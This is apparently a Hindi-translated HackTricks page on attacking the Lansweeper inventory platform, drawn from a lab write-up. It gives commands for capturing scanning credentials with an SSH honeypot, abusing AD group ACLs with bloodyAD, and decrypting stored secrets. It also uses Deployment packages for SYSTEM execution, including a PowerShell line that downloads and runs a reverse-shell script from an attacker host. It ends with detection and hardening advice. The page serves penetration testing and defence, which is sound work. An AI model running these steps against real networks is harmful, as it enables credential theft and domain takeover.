# <span class="translation-source-anchor" id="lansweeper-abuse-credential-harvesting-secrets-decryption-and-deployment-rce"></span>Lansweeper का दुरुपयोग: क्रेडेंशियल्स की चोरी, सीक्रेट्स का डिक्रिप्शन और डिप्लॉयमेंट के ज़रिए RCE

{{#include ../../banners/hacktricks-training.md}}

Lansweeper एक IT एसेट डिस्कवरी और इन्वेंटरी प्लेटफ़ॉर्म है, जिसे आमतौर पर Windows पर तैनात किया जाता है और Active Directory के साथ एकीकृत किया जाता है। Lansweeper में कॉन्फ़िगर किए गए क्रेडेंशियल्स का उपयोग इसके स्कैनिंग इंजन SSH, SMB/WMI और WinRM जैसे प्रोटोकॉल के ज़रिए एसेट्स पर प्रमाणित होने के लिए करते हैं। गलत कॉन्फ़िगरेशन से अक्सर ये संभव हो जाता है:

- स्कैनिंग लक्ष्य को हमलावर के नियंत्रण वाले होस्ट (हनीपॉट) पर रीडायरेक्ट करके क्रेडेंशियल्स को बीच में पकड़ना
- रिमोट एक्सेस पाने के लिए Lansweeper-संबंधित समूहों के ज़रिए उजागर हुए AD ACLs का दुरुपयोग
- होस्ट पर ही Lansweeper में कॉन्फ़िगर किए गए सीक्रेट्स (कनेक्शन स्ट्रिंग्स और संग्रहीत स्कैनिंग क्रेडेंशियल्स) को डिक्रिप्ट करना
- Deployment सुविधा के ज़रिए प्रबंधित एंडपॉइंट्स पर कोड निष्पादित करना (अक्सर SYSTEM के रूप में)

यह पृष्ठ एंगेजमेंट के दौरान इन व्यवहारों का दुरुपयोग करने के लिए हमलावरों के व्यावहारिक वर्कफ़्लो और कमांड का सारांश देता है।

## <span class="translation-source-anchor" id="1-harvest-scanning-credentials-via-honeypot-ssh-example"></span>1) हनीपॉट के ज़रिए स्कैनिंग क्रेडेंशियल्स हासिल करना (SSH उदाहरण)

विचार: एक Scanning Target बनाएँ जो आपके होस्ट की ओर इंगित करे और मौजूदा Scanning Credentials को उससे मैप करें। स्कैन चलने पर, Lansweeper उन क्रेडेंशियल्स से प्रमाणित होने की कोशिश करेगा और आपका हनीपॉट उन्हें पकड़ लेगा।<sup>[[1]](#references)</sup>

चरणों का अवलोकन (वेब UI):
- स्कैनिंग → स्कैनिंग लक्ष्य → स्कैनिंग लक्ष्य जोड़ें
  - प्रकार: IP Range (या Single IP) = आपका VPN IP
  - SSH पोर्ट को किसी पहुँच योग्य पोर्ट पर कॉन्फ़िगर करें (उदाहरण के लिए, यदि 22 ब्लॉक है तो 2022)
  - शेड्यूल अक्षम करें और मैन्युअल रूप से शुरू करने की योजना बनाएँ
- Scanning → Scanning Credentials → सुनिश्चित करें कि Linux/SSH क्रेडेंशियल्स मौजूद हैं; उन्हें नए लक्ष्य से मैप करें (ज़रूरत के अनुसार सभी सक्षम करें)
- लक्ष्य पर “Scan now” पर क्लिक करें
- एक SSH हनीपॉट चलाएँ और आज़माए गए username/password को प्राप्त करें

sshesame के साथ उदाहरण:<sup>[[2]](#references)</sup>

```yaml
# sshesame.yaml
server:
  listen_address: 0.0.0.0:2022
```

```bash
# Prefer a current release/container; the package in Debian-derived repositories may be stale
sshesame -config sshesame.yaml

# Or run the maintained container image
docker run --rm -it -p 2022:2022 \
  -v "$PWD/sshesame.yaml:/config.yaml:ro" ghcr.io/jaksi/sshesame
# Expect client banner similar to RebexSSH and cleartext creds
# authentication for user "svc_inventory_lnx" with password "<password>" accepted
# connection with client version "SSH-2.0-RebexSSH_5.0.x" established
```

DC सेवाओं के विरुद्ध पकड़े गए क्रेडेंशियल्स की पुष्टि करें:

```bash
# SMB/LDAP/WinRM checks (NetExec)
netexec smb   inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec ldap  inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

टिप्पणियाँ
- अन्य प्रोटोकॉल इसके समान नहीं हैं: SMB/WinRM लिसनर को आमतौर पर स्पष्ट-पाठ पासवर्ड के बजाय NTLM challenge-response मिलता है। इसे क्रैक करना या रिले करना, बातचीत के दौरान तय हुए प्रोटोकॉल सुरक्षा उपायों पर निर्भर करता है; [नेटवर्क पॉइज़निंग और रिले हमले](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md) देखें। SSH पासवर्ड प्रमाणीकरण आम तौर पर स्पष्ट-पाठ पाने का सबसे सरल मामला है।
- SSH सार्वजनिक-कुंजी प्रमाणीकरण से सर्वर को username और सार्वजनिक-कुंजी फ़िंगरप्रिंट पता चलता है, **नहीं** कि निजी कुंजी या उसका पासफ़्रेज़। हनीपॉट से इन्हें उजागर होने की अपेक्षा करने के बजाय, समझौता किए गए Lansweeper सर्वर से कुंजी-आधारित क्रेडेंशियल्स प्राप्त करें।<sup>[[2]](#references)</sup>
- कई स्कैनर अपनी पहचान अलग-अलग क्लाइंट बैनर (जैसे, RebexSSH) से बताते हैं और सामान्य कमांड (uname, whoami आदि) चलाने की कोशिश करते हैं।

### <span class="translation-source-anchor" id="credential-selection-order-matters"></span>क्रेडेंशियल चुनने का क्रम मायने रखता है

दोबारा स्कैन करने पर, Lansweeper पहले उस क्रेडेंशियल को फिर से आज़माता है जो उस एसेट के लिए पिछली बार सफल रहा था, फिर स्पष्ट रूप से मैप किए गए क्रेडेंशियल को उनके कॉन्फ़िगर किए गए क्रम में, और अंत में उसी प्रकार के वैश्विक क्रेडेंशियल को। इसलिए, पहले पासवर्ड प्रमाणीकरण को स्वीकार करने वाला हनीपॉट आम तौर पर बाद के फ़ॉलबैक क्रेडेंशियल नहीं देख पाएगा; अधिकृत क्रेडेंशियल-पथ आकलन के दौरान, यदि उद्देश्य फ़ॉलबैक का पूरा क्रम सत्यापित करना है, तो प्रयासों को लॉग करें और अस्वीकार करें।<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="2-ad-acl-abuse-gain-remote-access-by-adding-yourself-to-an-app-admin-group"></span>2) AD ACL का दुरुपयोग: ऐप-एडमिन समूह में स्वयं को जोड़कर रिमोट ऐक्सेस प्राप्त करें

समझौता किए गए खाते से प्रभावी अधिकारों की गणना करने के लिए BloodHound का उपयोग करें। एक आम निष्कर्ष यह होता है कि स्कैनर-विशिष्ट या ऐप-विशिष्ट समूह (जैसे, “Lansweeper Discovery”) के पास किसी विशेषाधिकार-युक्त समूह (जैसे, “Lansweeper Admins”) पर GenericAll अधिकार होते हैं। यदि विशेषाधिकार-युक्त समूह “Remote Management Users” का भी सदस्य है, तो स्वयं को जोड़ने के बाद WinRM उपलब्ध हो जाता है।<sup>[[1]](#references)[[5]](#references)</sup>

कलेक्शन के उदाहरण:

```bash
# NetExec collection with LDAP
netexec ldap inventory.sweep.vl -u svc_inventory_lnx -p '<password>' --bloodhound -c All --dns-server <DC_IP>

# RustHound-CE collection (zip for BH CE import)
rusthound-ce --domain sweep.vl -u svc_inventory_lnx -p '<password>' -c All --zip
```

BloodyAD (Linux) से समूह पर GenericAll का फायदा उठाएँ:<sup>[[4]](#references)</sup>

```bash
# Add our user into the target group
bloodyAD --host inventory.sweep.vl -d sweep.vl -u svc_inventory_lnx -p '<password>' \
  add groupMember "Lansweeper Admins" svc_inventory_lnx

# Confirm WinRM access if the group grants it
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

फिर एक इंटरैक्टिव शेल प्राप्त करें:

```bash
evil-winrm -i inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

सुझाव: Kerberos ऑपरेशन समय-संवेदी होते हैं। यदि आपको KRB_AP_ERR_SKEW त्रुटि मिले, तो पहले DC के साथ समय सिंक करें:

```bash
sudo ntpdate <dc-fqdn-or-ip>   # or rdate -n <dc-ip>
```

## <span class="translation-source-anchor" id="3-decrypt-lansweeper-configured-secrets-on-the-host"></span>3) होस्ट पर Lansweeper द्वारा कॉन्फ़िगर किए गए सीक्रेट डिक्रिप्ट करें

Lansweeper सर्वर पर, ASP.NET साइट आम तौर पर एक एन्क्रिप्टेड कनेक्शन स्ट्रिंग और एप्लिकेशन द्वारा उपयोग की जाने वाली एक सिमेट्रिक कुंजी संग्रहीत करती है। उपयुक्त स्थानीय ऐक्सेस के साथ, आप DB कनेक्शन स्ट्रिंग डिक्रिप्ट कर सकते हैं और फिर संग्रहीत स्कैनिंग क्रेडेंशियल निकाल सकते हैं।<sup>[[1]](#references)</sup>

सामान्य स्थान:
- वेब कॉन्फ़िगरेशन: `C:\Program Files (x86)\Lansweeper\Website\web.config`
  - `<connectionStrings configProtectionProvider="DataProtectionConfigurationProvider">` … `<EncryptedData>…`
- एप्लिकेशन कुंजी: `C:\Program Files (x86)\Lansweeper\Key\Encryption.txt`

संग्रहीत क्रेडेंशियल को डिक्रिप्ट और डंप करने की प्रक्रिया स्वचालित करने के लिए SharpLansweeperDecrypt का उपयोग करें। बिना किसी आर्ग्युमेंट के, मौजूदा एक्ज़ीक्यूटेबल `web.config` को डिक्रिप्ट करता है, डेटाबेस से कनेक्ट करता है और सभी कॉन्फ़िगर किए गए स्कैनिंग क्रेडेंशियल डंप करता है; एन्क्रिप्टेड मान और की फ़ाइल पहले से उपलब्ध होने पर `-e` ऑफ़लाइन/मैन्युअल डिक्रिप्शन का विकल्प भी देता है:<sup>[[3]](#references)</sup>

```powershell
# Automatic: use the default web.config and Encryption.txt locations
.\SharpLansweeperDecrypt.exe

# Manual: decrypt one database value with an explicit key file
.\SharpLansweeperDecrypt.exe -e '<encrypted-base64-value>' `
  -p 'C:\Program Files (x86)\Lansweeper\Key\Encryption.txt'

# The repository also provides LansweeperDecrypt.ps1 when loading .NET tooling is unsuitable
powershell -ExecutionPolicy Bypass -File .\LansweeperDecrypt.ps1
```

अपेक्षित आउटपुट में DB कनेक्शन की जानकारी और सादे-पाठ वाले स्कैनिंग क्रेडेंशियल शामिल होते हैं, जैसे पूरे एस्टेट में उपयोग किए जाने वाले Windows और Linux खाते। डोमेन होस्ट पर इनके पास अक्सर उन्नत स्थानीय अधिकार होते हैं:

```text
Inventory Windows  SWEEP\svc_inventory_win  <StrongPassword!>
Inventory Linux    svc_inventory_lnx        <StrongPassword!>
```

विशेषाधिकार-युक्त ऐक्सेस के लिए पुनर्प्राप्त Windows स्कैनिंग क्रेडेंशियल का उपयोग करें:

```bash
netexec winrm inventory.sweep.vl -u svc_inventory_win -p '<StrongPassword!>'
# Typically local admin on the Lansweeper-managed host; often Administrators on DCs/servers
```

## <span class="translation-source-anchor" id="4-lansweeper-deployment--system-rce"></span>4) Lansweeper परिनियोजन → सिस्टम RCE

“Lansweeper Admins” के सदस्य के रूप में, वेब UI में Deployment और Configuration उपलब्ध होते हैं। Deployment → Deployment packages के अंतर्गत, आप ऐसे पैकेज बना सकते हैं जो लक्षित एसेट पर मनमाने कमांड चलाते हैं। Lansweeper लक्ष्य के Task Scheduler और `C$` तक पहुँचने के लिए प्रशासनिक स्कैनिंग क्रेडेंशियल का उपयोग करता है, फिर डिप्लॉयमेंट के लिए एक टास्क बनाता है। जब पैकेज **System Account** रन मोड का उपयोग करता है, तो पेलोड `NT AUTHORITY\SYSTEM` के रूप में चलता है; अन्य रन मोड मैप किए गए स्कैनिंग क्रेडेंशियल या वर्तमान में लॉग-इन उपयोगकर्ता का उपयोग कर सकते हैं, इसलिए SYSTEM मान लेने के बजाय चुने गए मोड की पुष्टि करें।<sup>[[1]](#references)[[7]](#references)</sup>

मुख्य चरण:
- ऐसा नया Deployment पैकेज बनाएँ जो PowerShell या cmd का वन-लाइनर चलाए (रिवर्स शेल, उपयोगकर्ता जोड़ना आदि)।
- वांछित एसेट को लक्षित करें (जैसे, DC/होस्ट जहाँ Lansweeper चलता है) और Deploy/Run now पर क्लिक करें।
- SYSTEM के रूप में अपना शेल प्राप्त करें।

उदाहरण पेलोड (PowerShell):

```powershell
# Simple test
powershell -nop -w hidden -c "whoami > C:\Windows\Temp\ls_whoami.txt"

# Reverse shell example (adapt to your listener)
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://<attacker>/rs.ps1')"
```

OPSEC
- डिप्लॉयमेंट कार्रवाइयाँ बहुत शोर करती हैं और Lansweeper तथा Windows इवेंट लॉग में लॉग छोड़ती हैं। इनका विवेकपूर्ण उपयोग करें।

### <span class="translation-source-anchor" id="deployment-artifacts-and-a-second-credential-exposure-point"></span>डिप्लॉयमेंट आर्टिफ़ैक्ट और क्रेडेंशियल उजागर होने का एक दूसरा बिंदु

स्कैनर `C:\Windows\LSDeployment` के ज़रिए अपना डिप्लॉयमेंट एक्ज़ीक्यूटेबल `C$` में लिखता है। पैकेज फ़ाइलें आम तौर पर `DefaultPackageShare$` से पढ़ी जाती हैं, जिसका बैकएंड `C:\Program Files (x86)\Lansweeper\PackageShare` है, या IP-रेंज-विशिष्ट पैकेज शेयर से। महत्वपूर्ण बात यह है कि Lansweeper के दस्तावेज़ों के अनुसार, पैकेज-शेयर क्रेडेंशियल डिप्लॉयमेंट पाने वाले हर कंप्यूटर की रजिस्ट्री में **प्रतिवर्ती रूप से एन्क्रिप्ट किए गए रूप में संग्रहीत** होता है। किसी समझौता किए गए प्रबंधित एंडपॉइंट को उस शेयर खाते के संभावित खुलासे का बिंदु मानें, और Lansweeper गतिविधि का पुनर्निर्माण करते समय डिप्लॉयमेंट डायरेक्टरी, शेड्यूल किए गए टास्क का इतिहास और कॉन्फ़िगर किए गए पैकेज शेयरों की जाँच करें।<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="detection-and-hardening"></span>पहचान और सुरक्षा-कठोरता

- अनाम SMB गणनाओं को सीमित करें या बंद करें। RID cycling और Lansweeper शेयरों तक असामान्य पहुँच की निगरानी करें।
- आउटबाउंड नियंत्रण: स्कैनर होस्ट से बाहर जाने वाले SSH/SMB/WinRM को रोकें या सख्ती से सीमित करें। गैर-मानक पोर्ट (जैसे, 2022) और Rebex जैसे असामान्य क्लाइंट बैनर पर अलर्ट दें।
- `Website\\web.config` और `Key\\Encryption.txt` को सुरक्षित रखें। सीक्रेट्स को वॉल्ट में रखें और उजागर होने पर उन्हें बदलें। जहाँ संभव हो, न्यूनतम विशेषाधिकार वाले सर्विस खाते और gMSA का उपयोग करने पर विचार करें।
- AD निगरानी: Lansweeper-संबंधित समूहों (जैसे, “Lansweeper Admins”, “Remote Management Users”) में बदलावों और विशेषाधिकार प्राप्त समूहों की सदस्यता पर GenericAll/Write अधिकार देने वाले ACL बदलावों पर अलर्ट दें।
- Deployment पैकेज के निर्माण/बदलाव/निष्पादन का ऑडिट करें और नए रिमोट शेड्यूल किए गए टास्क को `C:\Windows\LSDeployment` में लिखे जाने से जोड़कर देखें; ऐसे पैकेजों पर अलर्ट दें जो `cmd.exe`/`powershell.exe` चलाते हों या अप्रत्याशित आउटबाउंड कनेक्शन बनाते हों।
- पैकेज-शेयर क्रेडेंशियल को केवल **Read & Execute** अनुमति दें और उन्हें प्रशासन के लिए कभी दोबारा उपयोग न करें। जहाँ व्यावहारिक हो, एजेंट-आधारित इन्वेंटरी को प्राथमिकता दें: यदि सभी कंप्यूटरों को एजेंट से स्कैन किया जाता है और डिप्लॉयमेंट मॉड्यूल का उपयोग नहीं होता, तो Lansweeper को संग्रहीत कंप्यूटर स्कैनिंग क्रेडेंशियल की आवश्यकता नहीं होती।<sup>[[6]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="related-topics"></span>संबंधित विषय
- [SMB/LSA/SAMR गणना और RID साइकलिंग](../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md)
- [Kerberos प्रमाणीकरण और क्लॉक-स्क्यू संबंधी विचार](kerberos-authentication.md)
- [BloodHound पथ विश्लेषण](bloodhound.md)
- [WinRM का उपयोग और पार्श्विक गतिविधि](../lateral-movement/winrm.md)



## <span class="translation-source-anchor" id="references"></span>संदर्भ
- [1] [HTB: Sweep — Lansweeper स्कैनिंग, AD ACLs और रहस्यों का दुरुपयोग करके DC पर नियंत्रण (0xdf)](https://0xdf.gitlab.io/2025/08/14/htb-sweep.html)
- [2] [sshesame (SSH हनीपॉट)](https://github.com/jaksi/sshesame)
- [3] [SharpLansweeperDecrypt](https://github.com/Yeeb1/SharpLansweeperDecrypt)
- [4] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [5] [BloodHound CE](https://github.com/SpecterOps/BloodHound)
- [6] [स्कैनिंग क्रेडेंशियल बनाएँ और मैप करें — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/create-and-map-scanning-credentials)
- [7] [डिप्लॉयमेंट की आवश्यकताएँ — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/deployment-requirements)
{{#include ../../banners/hacktricks-training.md}}
